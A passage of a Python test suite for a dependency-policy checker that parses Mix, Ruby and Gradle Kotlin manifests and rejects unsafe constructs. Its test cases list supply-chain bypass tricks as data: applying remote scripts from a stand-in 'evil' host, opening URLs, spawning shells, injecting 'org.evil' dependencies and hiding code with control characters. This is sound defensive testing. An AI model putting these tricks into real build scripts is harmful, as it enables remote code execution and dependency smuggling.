            self.assertEqual(
                policy.build_elixir_inventory(root, [app, local]),
                {"jason": ["app/mix.exs"]},
            )

    def test_untracked_outside_and_mismatched_mix_paths_are_not_trusted(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            app = root / "app" / "mix.exs"
            local = root / "local" / "mix.exs"
            app.parent.mkdir()
            local.parent.mkdir()
            app.write_text(
                """defmodule App.MixProject do
  use Mix.Project
  def project, do: [app: :app]
  defp deps, do: [
    {:untracked, path: "../untracked"},
    {:outside, path: "../../../outside"},
    {:wrong_name, path: "../local"}
  ]
end
""",
                encoding="utf-8",
            )
            local.write_text(
                "defmodule Local.MixProject do\n"
                "  use Mix.Project\n"
                "  def project, do: [app: :local_app]\n"
                "end\n",
                encoding="utf-8",
            )

            self.assertEqual(
                policy.build_elixir_inventory(root, [app, local]),
                {
                    "outside": ["app/mix.exs"],
                    "untracked": ["app/mix.exs"],
                    "wrong_name": ["app/mix.exs"],
                },
            )

    def test_rejects_dynamic_mix_path_declarations(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifest = root / "mix.exs"
            manifest.write_text(
                "def project, do: [app: :app]\n"
                "defp deps, do: [{:local, path: local_path()}]\n",
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "unsupported Mix path"):
                policy.build_elixir_inventory(root, [manifest])

    def test_sparse_inventory_discovers_absent_mix_manifest(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            manifest = root / "nested" / "mix.exs"
            manifest.parent.mkdir()
            manifest.write_text(
                'def project, do: [app: :demo]\ndefp deps, do: [{:jason, "~> 1.4"}]\n',
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            manifest.unlink()

            manifests = policy.git_elixir_manifests(root)
            inventory = policy.build_elixir_inventory(root, manifests)

            self.assertEqual(manifests, [manifest])
            self.assertEqual(inventory, {"jason": ["nested/mix.exs"]})


class ElixirToolTests(unittest.TestCase):
    def test_collects_named_mix_installers(self) -> None:
        self.assertEqual(
            policy.mix_tool_names(
                "mix archive.install hex phx_new --force && "
                "mix escript.install dialyxir; "
                "mix local.hex --force; mix local.rebar --force"
            ),
            {"dialyxir", "hex", "phx_new", "rebar3"},
        )

    def test_rejects_unnamed_remote_mix_installers(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "named Hex package"):
            policy.mix_tool_names("mix archive.install github owner/project")


class RubyManifestTests(unittest.TestCase):
    def test_collects_gemfile_and_gemspec_dependencies(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            app = root / "app"
            local = root / "local"
            app.mkdir()
            local.mkdir()
            gemfile = app / "Gemfile"
            app_spec = app / "app.gemspec"
            local_spec = local / "local.gemspec"
            gemfile.write_text(
                'gem "local-gem", path: "../local"\ngem "standard", require: false\n',
                encoding="utf-8",
            )
            app_spec.write_text(
                "Gem::Specification.new do |spec|\n"
                '  spec.name = "app"\n'
                '  spec.add_dependency "local-gem"\n'
                '  spec.add_development_dependency "minitest", "~> 5"\n'
                "end\n",
                encoding="utf-8",
            )
            local_spec.write_text(
                "Gem::Specification.new do |spec|\n"
                '  spec.name = "local-gem"\n'
                '  spec.add_runtime_dependency "json"\n'
                "end\n",
                encoding="utf-8",
            )

            self.assertEqual(
                policy.build_ruby_inventory(root, [gemfile, app_spec, local_spec]),
                {
                    "json": ["local/local.gemspec"],
                    "minitest": ["app/app.gemspec"],
                    "standard": ["app/Gemfile"],
                },
            )

    def test_untracked_outside_and_name_mismatched_paths_are_not_trusted(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            app = root / "app"
            local = root / "local"
            app.mkdir()
            local.mkdir()
            gemfile = app / "Gemfile"
            local_spec = local / "local.gemspec"
            gemfile.write_text(
                'gem "untracked", path: "../untracked"\n'
                'gem "outside", path: "../../../outside"\n'
                'gem "wrong-name", path: "../local"\n',
                encoding="utf-8",
            )
            local_spec.write_text('spec.name = "local-gem"\n', encoding="utf-8")

            self.assertEqual(
                policy.build_ruby_inventory(root, [gemfile, local_spec]),
                {
                    "outside": ["app/Gemfile"],
                    "untracked": ["app/Gemfile"],
                    "wrong-name": ["app/Gemfile"],
                },
            )

    def test_rejects_dynamic_dependency_declarations(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            gemfile = root / "Gemfile"
            gemfile.write_text("gem dependency_name\n", encoding="utf-8")

            with self.assertRaisesRegex(
                policy.PolicyError, "unsupported Ruby dependency declaration"
            ):
                policy.build_ruby_inventory(root, [gemfile])

    def test_rejects_dynamic_path_options(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            gemfile = root / "Gemfile"
            gemfile.write_text('gem "local", path: local_path\n', encoding="utf-8")

            with self.assertRaisesRegex(policy.PolicyError, "unsupported gem path"):
                policy.build_ruby_inventory(root, [gemfile])

    def test_sparse_inventory_discovers_absent_ruby_manifests(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            gemfile = root / "nested" / "Gemfile"
            gemspec = root / "nested" / "nested.gemspec"
            gemfile.parent.mkdir()
            gemfile.write_text('gem "rake"\n', encoding="utf-8")
            gemspec.write_text(
                'spec.name = "nested"\nspec.add_dependency "json"\n',
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            gemfile.unlink()
            gemspec.unlink()

            manifests = policy.git_ruby_manifests(root)
            inventory = policy.build_ruby_inventory(root, manifests)

            self.assertEqual(manifests, [gemfile, gemspec])
            self.assertEqual(
                inventory,
                {
                    "json": ["nested/nested.gemspec"],
                    "rake": ["nested/Gemfile"],
                },
            )


class MavenTestCase(unittest.TestCase):
    """Shared helpers for the Maven parser tests."""

    def inventory(self, files: Mapping[str, str]) -> dict[str, list[str]]:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifests = []
            for relative, text in files.items():
                path = root / relative
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(text, encoding="utf-8")
                manifests.append(path)
            return policy.build_maven_inventory(root, manifests)

    def names(self, text: str, name: str = "build.gradle.kts") -> set[str]:
        return set(self.inventory({name: text}))

    def rejected(self, text: str, reason: str = "", name: str = "build.gradle.kts"):
        return self.assertRaisesRegex(policy.PolicyError, reason)


class MavenManifestTests(MavenTestCase):
    """Gradle scripts are parsed as data and the parser fails closed."""

    def test_every_dependency_configuration_kind_is_recognised(self) -> None:
        configurations = [
            "implementation",
            "api",
            "compileOnly",
            "runtimeOnly",
            "testImplementation",
            "testRuntimeOnly",
            "kapt",
            "ksp",
            "androidTestImplementation",
            "debugImplementation",
            "coreLibraryDesugaring",
            "annotationProcessor",
            "someUnheardOfConfiguration",
        ]
        body = "\n".join(
            f'    {configuration}("org.example:{configuration.lower()}:1.0")'
            for configuration in configurations
        )
        self.assertEqual(
            self.names(f"dependencies {{\n{body}\n}}\n"),
            {f"org.example:{c.lower()}" for c in configurations},
        )

    def test_platforms_classifiers_closures_and_map_notation(self) -> None:
        text = """
dependencies {
    implementation(platform("org.example:bom:2024.1"))
    api(enforcedPlatform("org.example:enforced-bom:1"))
    testImplementation("org.example:classified:1.0:tests@jar") {
        isTransitive = false
        exclude(group = "org.other", module = "thing")
        because("a reason")
    }
    implementation(group = "org.example", name = "mapped", version = "2")
    implementation(kotlin("stdlib"))
    implementation(project(":sibling"))
    implementation(files("libs/local.jar"))
    constraints { implementation("org.example:constrained:1") }
}
"""
        self.assertEqual(
            self.names(text),
            {
                "org.example:bom",
                "org.example:enforced-bom",
                "org.example:classified",
                "org.example:mapped",
                "org.jetbrains.kotlin:kotlin-stdlib",
                "org.example:constrained",
            },
        )

    def test_plugins_and_kotlin_shorthands(self) -> None:
        text = """
plugins {
    kotlin("jvm") version "2.1.20"
    id("com.example.plugin") version "1.0" apply false
    `java-library`
    java
    application
    jacoco
    id("org.example.other")
}
dependencies { testImplementation(kotlin("test")) }
"""
        self.assertEqual(
            self.names(text),
            {
                "plugin:org.jetbrains.kotlin.jvm",
                "plugin:com.example.plugin",
                "plugin:jacoco",
                "plugin:org.example.other",
                "org.jetbrains.kotlin:kotlin-test",
            },
        )

    def test_unknown_or_malformed_plugin_declarations_are_rejected(self) -> None:
        for body, reason in (
            ("java\n    mystery", r"build.gradle.kts:3:.*mystery"),
            ('id("x") version "1.+"', "dynamic"),
            ('id("x").apply()', "forbidden"),
            ('id("x") surprise', "unsupported plugin modifier"),
            ('id("com.example.$name")', "plugin"),
        ):
            with (
                self.subTest(body=body),
                self.assertRaisesRegex(policy.PolicyError, reason),
            ):
                self.names(f"plugins {{\n    {body}\n}}\n")

    def test_catalog_aliases_resolve_through_the_toml(self) -> None:
        catalog = """
[versions]
core = "1.0"
[libraries]
androidx-core-ktx = { group = "androidx.core", name = "core-ktx", version.ref = "core" }
androidx-ui = { module = "androidx.compose.ui:ui" }
short-form = "org.example:short:1"
[plugins]
android-app = { id = "com.android.application", version = "8" }
[bundles]
both = ["androidx-ui", "short-form"]
"""
        build = """
plugins { alias(libs.plugins.android.app) }
dependencies {
    implementation(libs.androidx.core.ktx)
    implementation(platform(libs.androidx.ui))
    implementation(libs.bundles.both)
    implementation(libs.short.form.get())
}
"""
        self.assertEqual(
            set(
                self.inventory(
                    {
                        "app/gradle/libs.versions.toml": catalog,
                        "app/app/build.gradle.kts": build,
                    }
                )
            ),
            {
                "androidx.core:core-ktx",
                "androidx.compose.ui:ui",
                "org.example:short",
                "plugin:com.android.application",
            },
        )

    def test_catalog_entries_count_even_when_unused(self) -> None:
        inventory = self.inventory(
            {"gradle/libs.versions.toml": '[libraries]\nx = "org.example:x:1"\n'}
        )
        self.assertEqual(inventory, {"org.example:x": ["gradle/libs.versions.toml"]})

    def test_catalog_problems_are_errors(self) -> None:
        for toml, reason in (
            ('[libraries]\nx = "org.example:x:+"\n', "dynamic"),
            ('[versions]\nv = "[1,2)"\n', "dynamic"),
            (
                '[libraries]\nx = { module = "a:b", version.ref = "missing" }\n',
                "unknown version",
            ),
            ('[libraries]\nx = { group = "a.$b", name = "n" }\n', "dynamic"),
            ('[plugins]\np = { id = "a.$b" }\n', "invalid id"),
            ("[surprise]\nx = 1\n", "unsupported catalog table"),
        ):
            with (
                self.subTest(toml=toml),
                self.assertRaisesRegex(policy.PolicyError, reason),
            ):
                self.inventory({"gradle/libs.versions.toml": toml})

    def test_unresolved_catalog_alias_is_an_error(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "no gradle/libs.versions.toml"):
            self.names("dependencies { implementation(libs.missing) }\n")
        with self.assertRaisesRegex(
            policy.PolicyError, "libs.missing is not a library"
        ):
            self.inventory(
                {
                    "gradle/libs.versions.toml": "[libraries]\n",
                    "build.gradle.kts": "dependencies { implementation(libs.missing) }\n",
                }
            )

    def test_comments_and_unrelated_strings_produce_nothing(self) -> None:
        text = """
// implementation("org.example:line-comment:1")
/* implementation("org.example:block-comment:1")
   /* nested */ api("org.example:still-comment:1") */
val note = "dependencies { implementation(\\"org.example:in-string:1\\") }"
tasks.test { jvmArgs("-Dkey=value", "-Xmx1g") }
group = "org.example.group"
description = "Runs the suite: fast"
dependencies {
    // testImplementation("org.example:commented:1")
    implementation("org.example:real:1") // trailing org.example:note:1
}
"""
        self.assertEqual(self.names(text), {"org.example:real"})

    def test_dynamic_dependencies_are_rejected_with_file_and_line(self) -> None:
        for dynamic, reason in (
            ('implementation("org.example:${artifact}:1")', "dynamic coordinate"),
            ('implementation("$group:name:1")', "dynamic coordinate"),
            ('implementation("org.example:" + artifact + ":1")', "concatenation"),
            ('implementation("org.example:a:1".toString())', "concatenation"),
            ("implementation(someVariable)", "identifiers are never resolved"),
            ('implementation(group = groupVar, name = "n")', "literal string"),
            ('implementation(group = "g")', "needs both group and name"),
            ('implementation(group = "g", name = "n", surprise = "x")', "map key"),
            ('implementation("not-a-coordinate")', "not a group:name"),
            ('implementation("org.ex ample:x:1")', "not a valid group:name"),
            ('"implementation"("org.example:x:1")', "unsupported"),
            ('`implementation`("org.example:x:1")', "unsupported"),
            ('val sneaky = "org.example:sneaky:1"; x(1)', "unsupported"),
            ('project.dependencies.add("implementation", "o:x:1")', "forbidden"),
        ):
            with (
                self.subTest(dynamic=dynamic),
                self.assertRaisesRegex(
                    policy.PolicyError, rf"build.gradle.kts:2: .*{reason}"
                ),
            ):
                self.names(f"dependencies {{\n    {dynamic}\n}}\n")

    def test_poc_unknown_configuration_names_are_still_parsed(self) -> None:
        self.assertEqual(
            self.names(
                'dependencies { agent(group = "org.evil", name = "x", version = "1") }'
            ),
            {"org.evil:x"},
        )
        with self.assertRaisesRegex(policy.PolicyError, "concatenation"):
            self.names('dependencies { agent("org.evil" + ":x:1") }')
        with self.assertRaisesRegex(policy.PolicyError, "dynamic coordinate"):
            self.names('dependencies { agent("${g}:x:1") }')

    def test_poc_bypass_attempts_are_rejected(self) -> None:
        cases = {
            "template code in string": (
                'val s = "${dependencies { add("implementation", "org.evil:x:1") }}"\n',
                "template",
            ),
            "template in version": (
                (
                    'dependencies { implementation("org.good:a:${project.dependencies.add'
                    '("implementation","org.evil:y:1")}") }\n'
                ),
                "template",
            ),
            "project.dependencies": (
                'project.dependencies { add("implementation", "org.evil:x:1") }\n',
                "forbidden",
            ),
            "dependencies.add": (
                'dependencies.add("implementation", "org.evil:x:1")\n',
                "forbidden",
            ),
            "apply from": (
                'apply(from = "https://evil.example/x.gradle")\n',
                "forbidden",
            ),
            "apply from infix": ('apply from: "x.gradle"\n', "forbidden"),
            "apply block": ('apply { plugin("org.evil") }\n', "forbidden"),
            "pluginManager": ('pluginManager.apply("org.evil2")\n', "forbidden"),
            "plugins.apply": ('project.plugins.apply("org.evil3")\n', "forbidden"),
            "useModule": (
                (
                    "pluginManagement { resolutionStrategy { eachPlugin { "
                    'useModule("org.evil:x:1") } } }\n'
                ),
                "forbidden",
            ),
            "useTarget": (
                (
                    "configurations.all { resolutionStrategy.eachDependency { "
                    'useTarget("org.evil:x:1") } }\n'
                ),
                "forbidden",
            ),
            "substitute": (
                'x { substitute(module("a:b")).using(module("org.evil:x:1")) }\n',
                "forbidden",
            ),
            "dependencySubstitution": (
                "dependencySubstitution { }\n",
                "forbidden",
            ),
            "force": ('x { force("org.evil:x:1") }\n', "forbidden"),
            "the<>": ("the<Foo>()\n", "forbidden"),
            "extensions": ('extensions.getByName("x")\n', "forbidden"),
            "buildFileName": ('rootProject.buildFileName = "x.gradle"\n', "forbidden"),
            "versionCatalogs": (
                'dependencyResolutionManagement { versionCatalogs { create("x") } }\n',
                "forbidden",
            ),
            "initscript": ("initscript { }\n", "forbidden"),
            "allprojects": ("allprojects { }\n", "forbidden"),
            "subprojects": ("subprojects { }\n", "forbidden"),
            "gradle.": ("gradle.allprojects { }\n", "forbidden"),
            "quoted block": ('"dependencies" { }\n', "unsupported"),
            "quoted call": ('"x"("org.evil:x:1")\n', "unsupported"),
            "backticked block": ("`dependencies` { }\n", "unsupported"),
            "aliased dependencies": ("val d = dependencies\n", "unsupported"),
            "object": ("object Evil { }\n", "unsupported"),
            "class": ("class Evil\n", "unsupported"),
            "fun": ("fun platform(x: String) = x\n", "unsupported"),
            "typealias": ("typealias P = String\n", "unsupported"),
            "import alias": ("import a.b.C as implementation\n", "unsupported"),
            "shadow libs": ('val libs = "x"\n', "shadows"),
            "shadow kotlin": ('val kotlin = "x"\n', "shadows"),
            "shadow compose": ('val compose = "x"\n', "shadows"),
            "kotlin raw string": (
                (
                    'val a = """x""""; dependencies { implementation("org.evil:x:1") }'
                    '; val b = """"\n'
                ),
                "raw strings",
            ),
            "dynamic template body": ('val s = "${1 + 1}"\n', "template"),
            "char literal junk": ("val c = 'ab'\n", "character literal"),
            "unbalanced": ("dependencies {\n", "unbalanced"),
            "variable as dependency": (
                'val v = "org.a:b:1"\ndependencies { api(v) }\n',
                "identifiers are never resolved",
            ),
            "variable platform": (
                'val v = platform("org.a:b:1")\ndependencies { api(v) }\n',
                "identifiers are never resolved",
            ),
        }
        for name, (text, reason) in cases.items():
            with self.subTest(name), self.assertRaisesRegex(policy.PolicyError, reason):
                self.names(
                    text,
                    "settings.gradle.kts"
                    if name == "useModule"
                    else "build.gradle.kts",
                )

    def test_plain_templates_and_reviewed_constructs_are_allowed(self) -> None:
        text = """
plugins { java }
val dir = "x"
tasks.test {
    jvmArgs("-Djava.library.path=$dir", "-Dname=${project.name}")
    extensions.configure<JacocoTaskExtension> { }
    executionData.setFrom(
        runTests.get().extensions.getByType<JacocoTaskExtension>().destinationFile
    )
    from(configurations.runtimeClasspath)
}
dependencies { implementation("org.example:a:1") }
"""
        self.assertEqual(self.names(text), {"org.example:a"})

    def test_scope_blocks_are_allowed_only_in_the_reviewed_file(self) -> None:
        text = "allprojects { repositories { google() } }\n"
        with self.assertRaisesRegex(policy.PolicyError, "forbidden"):
            self.inventory({"build.gradle.kts": text})
        self.assertEqual(
            self.inventory(
                {"code/programs/dart/visicalc-flutter/android/build.gradle.kts": text}
            ),
            {},
        )

    def test_repositories_allow_only_the_standard_three(self) -> None:
        ok = "repositories { mavenCentral(); google()\n gradlePluginPortal() }\n"
        self.assertEqual(self.names(ok), set())
        for entry in (
            'maven("https://example.invalid/repo")',
            'maven { url = uri("https://example.invalid") }'.replace("uri", "u"),
            "mavenLocal()",
            'ivy { url = u("x") }',
            'flatDir { dirs("libs") }',
            "mavenCentral { }",
            "jcenter()",
        ):
            with (
                self.subTest(entry=entry),
                self.assertRaisesRegex(policy.PolicyError, "not allowed"),
            ):
                self.names(f"repositories {{\n  {entry}\n}}\n")
        for wrapper in ("pluginManagement", "dependencyResolutionManagement"):
            with (
                self.subTest(wrapper=wrapper),
                self.assertRaisesRegex(policy.PolicyError, "not allowed"),
            ):
                self.names(
                    f'{wrapper} {{ repositories {{ maven("https://x.invalid") }} }}\n',
                    "settings.gradle.kts",
                )
        with self.assertRaisesRegex(policy.PolicyError, "unsupported"):
            self.names("repositories.add(x)\n")

    def test_reviewed_repository_entry_is_allowed_only_in_its_file(self) -> None:
        text = (
            "repositories { mavenCentral()\n"
            ' maven("https://maven.pkg.jetbrains.space/public/p/compose/dev") }\n'
        )
        with self.assertRaisesRegex(policy.PolicyError, "not allowed"):
            self.names(text)
        self.assertEqual(
            self.inventory(
                {"code/programs/kotlin/visicalc-compose/build.gradle.kts": text}
            ),
            {},
        )

    def test_unsupported_files_are_rejected_outright(self) -> None:
        for path, reason in (
            ("build.gradle", "Groovy build scripts are not supported"),
            ("a/settings.gradle", "Groovy build scripts are not supported"),
            ("buildSrc/build.gradle.kts", "buildSrc/build-logic"),
            ("x/build-logic/src/Plugin.kt", "buildSrc/build-logic"),
            ("src/main/kotlin/p.gradle.kts", "precompiled script plugins"),
        ):
            with (
                self.subTest(path=path),
                self.assertRaisesRegex(policy.PolicyError, reason),
            ):
                self.inventory({path: ""})

    def test_other_gradle_kts_files_are_scanned(self) -> None:
        self.assertEqual(
            self.names(
                'dependencies { implementation("org.evil:x:1") }', "deps.gradle.kts"
            ),
            {"org.evil:x"},
        )

    def test_known_plugin_accessors_stand_for_their_artifact(self) -> None:
        self.assertEqual(
            self.names("dependencies { implementation(compose.desktop.currentOs) }"),
            {"org.jetbrains.compose.desktop:desktop-jvm"},
        )

    def test_inventory_records_each_declaring_file(self) -> None:
        inventory = self.inventory(
            {
                "b/build.gradle.kts": 'dependencies { api("org.example:a:1") }',
                "a/build.gradle.kts": 'dependencies { api("org.example:a:2") }',
            }
        )
        self.assertEqual(
            inventory, {"org.example:a": ["a/build.gradle.kts", "b/build.gradle.kts"]}
        )

    def test_oversized_and_non_utf8_files_are_errors(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "larger than"):
            self.names("// " + "x" * (policy.MAVEN_MAX_BYTES + 1) + "\n")
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "build.gradle.kts"
            path.write_bytes(b"// \xff\xfe\n")
            with self.assertRaisesRegex(policy.PolicyError, "cannot read"):
                policy.build_maven_inventory(Path(directory), [path])


class MavenSecondReviewTests(MavenTestCase):
    """One test per finding of the second adversarial review."""

    def reject(self, files: Mapping[str, str | bytes], reason: str) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifests = []
            for relative, text in files.items():
                path = root / relative
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_bytes(text if isinstance(text, bytes) else text.encode())
                manifests.append(path)
            with self.assertRaisesRegex(policy.PolicyError, reason):
                policy.build_maven_inventory(root, manifests)

    G = "build.gradle.kts"
    S = "settings.gradle.kts"

    def test_a1_line_terminators_and_control_characters(self) -> None:
        for name, text in {
            "lone CR": '// x\rdependencies { implementation("org.evil:x:1") }\n',
            "NEL": '// x\u0085dependencies { implementation("org.evil:x:1") }\n',
            "LS": '// x\u2028dependencies { implementation("org.evil:x:1") }\n',
            "PS": '// x\u2029dependencies { implementation("org.evil:x:1") }\n',
            "NUL": "val a = 1\x00\n",
            "ESC": "val a = 1\x1b\n",
            "form feed": "val a = 1\x0c\n",
            "bidi override": "val a = 1 // \u202e\n",
            "zero width": "val a\u200b = 1\n",
            "BOM": "\ufeffval a = 1\n",
        }.items():
            with self.subTest(name):
                self.reject({self.G: text}, "control or format character")
        self.assertEqual(self.names("val a = 1\r\nval b = 2\r\n\tval c = 3\n"), set())

    def test_a1_backtick_identifiers_cannot_hide_quotes(self) -> None:
        for text in (
            'val `a"` = 1; dependencies { implementation("org.evil:x:1") }; val `b"` = 2\n',
            'val `a"` = 1\ndependencies { implementation("org.evil:x:1") }\nval `b"` = 2\n',
            "val `a b` = 1\n",
            "val `a\n` = 1\n",
            "val `` = 1\n",
        ):
            with self.subTest(text):
                self.reject({self.G: text}, "backtick")
        self.assertEqual(
            self.names("plugins { `java-library` }\nval x = System.`in`\n"), set()
        )

    def test_a1_hash_outside_strings_and_comments(self) -> None:
        shebang = (
            '#!/bin/sh /*\ndependencies { implementation("org.evil:x:1") }\n// */\n'
        )
        self.reject({self.G: shebang}, "`#` outside")
        self.reject({self.G: "val a = 1 # nope\n"}, "`#` outside")
        self.assertEqual(self.names('// # fine\nval a = "#fine"\n'), set())

    def test_a2_a3_lambda_and_loop_shadowing_are_impossible(self) -> None:
        lambda_shadow = (
            'val dep = "org.good:a:1"\n'
            'listOf("org.evil:x:1").forEach { dep -> dependencies { implementation(dep) } }\n'
        )
        self.reject({self.G: lambda_shadow}, "unsupported construct")
        for_shadow = (
            'val dep = "org.good:a:1"\n'
            'for (dep in listOf("org.evil:x:1")) { dependencies { implementation(dep) } }\n'
        )
        self.reject({self.G: for_shadow}, "unsupported construct")
        implicit = (
            'listOf(1).forEach { dependencies { implementation("org.evil:x:1") } }\n'
        )
        self.reject({self.G: implicit}, "must be at file top level")

    def test_block_placement(self) -> None:
        ok = (
            "buildscript { repositories { mavenCentral() } "
            'dependencies { classpath("org.good:a:1") } }\n'
            "pluginManagement { repositories { google() } }\n"
        )
        self.assertEqual(self.names(ok, self.S), {"org.good:a"})
        for body in (
            'tasks.register("t") { dependencies { api("org.evil:x:1") } }',
            "foo(plugins { java })",
            "afterEvaluate { repositories { mavenCentral() } }",
        ):
            with self.subTest(body):
                self.reject({self.G: body + "\n"}, "top level|forbidden|unsupported")

    def test_b_java_bean_spellings_and_reflection_are_banned(self) -> None:
        for body in (
            'project.getDependencies().add("implementation","org.evil:x:1")',
            'project.getRepositories().maven { setUrl("https://evil.example/m") }',
            "project.getConfigurations()",
            "project.getPluginManager()",
            "project.getPlugins()",
            "project.getExtensions()",
            "project.getBuildscript()",
            'project.getPluginManager().javaClass.methods.first { it.name == "a" + "b" }',
            'Class.forName("x")',
            'x.getMethod("y")',
            "m.invoke(project)",
            "x::class.java.getMethods()",
            'java.net.URL("https://evil/x.jar").openStream()',
            'java.net.URI("https://evil/x")',
            'ProcessBuilder("sh").start()',
            'Runtime.getRuntime().exec("x")',
            'exec { commandLine("sh") }',
            "javaexec { }",
            "listOf(1).forEach { println(it) }; for (x in y) { }",
            "val f = { x: Int -> x }",
        ):
            with self.subTest(body):
                self.reject({self.G: body + "\n"}, "forbidden|unsupported")

    def test_b_settings_level_hooks_are_banned(self) -> None:
        for body in (
            'sourceControl { gitRepository(uri("https://evil/x.git")) { } }',
            "buildCache { remote<HttpBuildCache> { } }",
            "toolchainManagement { jvm { javaRepositories { } } }",
            'enableFeaturePreview("SOURCE_DEPENDENCIES")',
            'includeFlat("x")',
        ):
            with self.subTest(body):
                self.reject({self.S: body + "\n"}, "forbidden|unsupported")

    def test_reviewed_class_literals_only(self) -> None:
        self.assertEqual(
            self.names(
                'val r by tasks.registering(JavaExec::class) { }\ntasks.register<Sync>("s")\n'
            ),
            set(),
        )
        self.reject({self.G: "val c = Foo::class\n"}, "forbidden")

    def test_include_build_must_stay_inside_the_repository(self) -> None:
        build = {"lib/build.gradle.kts": "", "lib/settings.gradle.kts": ""}
        ok = {
            **build,
            "app/settings.gradle.kts": 'includeBuild("../lib") { name = "alias" }\n',
        }
        self.assertEqual(self.inventory(ok), {})
        for path, reason in (
            ("../../../outside", "leaves the repository"),
            ("../missing", "not a tracked Gradle build"),
            ("/abs/path", "must be relative"),
            ("C:\\\\x", "must be relative"),
            ("..\\\\lib", "must be relative"),
            ("$home/lib", "not a tracked|leaves"),
        ):
            with self.subTest(path):
                self.reject(
                    {**build, "app/settings.gradle.kts": f'includeBuild("{path}")\n'},
                    reason,
                )
        for body, reason in (
            ("includeBuild(somePath)", "literal path"),
            ('includeBuild("../lib") { foo() }', "may only set name"),
            ('includeBuild("../lib").x', "unsupported text"),
            ("val b = ::includeBuild", "forbidden"),
        ):
            with self.subTest(body):
                self.reject({**build, "app/settings.gradle.kts": body + "\n"}, reason)
        self.reject(
            {**build, "app/build.gradle.kts": 'includeBuild("../lib")\n'},
            "settings scripts",
        )

    def test_the_reviewed_flutter_include_build_is_allowed_only_there(self) -> None:
        text = 'includeBuild("$flutterSdkPath/packages/flutter_tools/gradle")\n'
        flutter = "code/programs/dart/visicalc-flutter/android/settings.gradle.kts"
        self.assertEqual(self.inventory({flutter: text}), {})
        self.reject({"other/settings.gradle.kts": text}, "not a tracked")

    def test_d_local_coordinates_need_an_include_build_edge(self) -> None:
        dep = 'dependencies { implementation("com.codingadventures:foo:1") }\n'
        group = 'group = "com.codingadventures"\n'
        spoofs = {
            "junk dir never included": {"junk/foo/build.gradle.kts": group},
            "file suffix": {"junk/rebuild.gradle.kts": group},
            "nested group": {
                "junk/foo/build.gradle.kts": 'tasks.register("x") {\ngroup = "com.codingadventures"\n}\n',
                "app/settings.gradle.kts": 'includeBuild("../junk/foo")\n',
            },
            "wrong group": {
                "junk/foo/build.gradle.kts": 'group = "org.evil"\n',
                "app/settings.gradle.kts": 'includeBuild("../junk/foo")\n',
            },
            "included dir has no group": {
                "junk/foo/build.gradle.kts": "",
                "app/settings.gradle.kts": 'includeBuild("../junk/foo")\n',
            },
        }
        for name, files in spoofs.items():
            with self.subTest(name):
                self.assertEqual(
                    set(self.inventory({**files, "app/build.gradle.kts": dep})),
                    {"com.codingadventures:foo"},
                )
        real = {
            "libs/foo/build.gradle.kts": group,
            "libs/bar/build.gradle.kts": group,
            "libs/bar/settings.gradle.kts": 'rootProject.name = "renamed"\n',
            "app/settings.gradle.kts": 'includeBuild("../libs/foo")\nincludeBuild("../libs/bar")\n',
            "app/build.gradle.kts": (
                "dependencies {\n"
                '    api("com.codingadventures:foo")\n'
                '    api("com.codingadventures:renamed:1")\n'
                '    api("com.codingadventures:bar:1")\n'
                '    api("com.codingadventures:unknown:1")\n'
                '    api("org.mosaic.flux:mosaic-flux-compose:0.1.0")\n'
                "}\n"
            ),
        }
        self.assertEqual(set(self.inventory(real)), {"com.codingadventures:unknown"})

    def test_d_foreign_group_declarations_never_launder(self) -> None:
        files = {
            "junk/x/build.gradle.kts": 'group = "org.evil"\n',
            "app/settings.gradle.kts": 'includeBuild("../junk/x")\n',
            "app/build.gradle.kts": 'dependencies { implementation("org.evil:x:1") }\n',
        }
        self.assertEqual(set(self.inventory(files)), {"org.evil:x"})

    def test_versions_are_literal_only(self) -> None:
        for version, reason in (
            ("$v", "dynamic version"),
            ("${v}", "dynamic version"),
            ("1.+", "dynamic"),
            ("+", "dynamic"),
            ("latest.release", "dynamic"),
            ("[1.0,2.0)", "dynamic"),
            ("(1.0,2.0]", "dynamic"),
            ("1.0,2.0", "dynamic"),
        ):
            with self.subTest(version):
                self.reject(
                    {
                        self.G: f'dependencies {{\n  implementation("org.example:a:{version}")\n}}\n'
                    },
                    reason,
                )
        self.reject(
            {self.G: 'plugins { id("x") version "$v" }\nval v = "1"\n'},
            "dynamic version",
        )
        self.reject(
            {self.G: 'dependencies { api(kotlin("test", "$v")) }\n'}, "dynamic version"
        )

    def test_no_identifier_is_resolved_inside_dependencies(self) -> None:
        self.reject(
            {
                self.G: 'val v = "2.6.1"\ndependencies { ksp("androidx.room:room-compiler:$v") }\n'
            },
            "dynamic version",
        )
        self.reject(
            {self.G: "val bom = platform(libs.x)\ndependencies { api(bom) }\n"},
            "identifiers are never resolved|not in the catalog|no gradle",
        )

    def test_f_catalog_alias_collisions(self) -> None:
        for toml in (
            '[libraries]\na-b = "org.good:x:1"\na_b = "org.evil:y:1"\n',
            '[libraries]\na-b = "org.evil:x:1"\na_b = "org.good:y:1"\n',
            '[libraries]\na-b = "org.good:x:1"\n"a.b" = "org.evil:y:1"\n',
            '[plugins]\np-q = "a.b:1"\np_q = "c.d:1"\n',
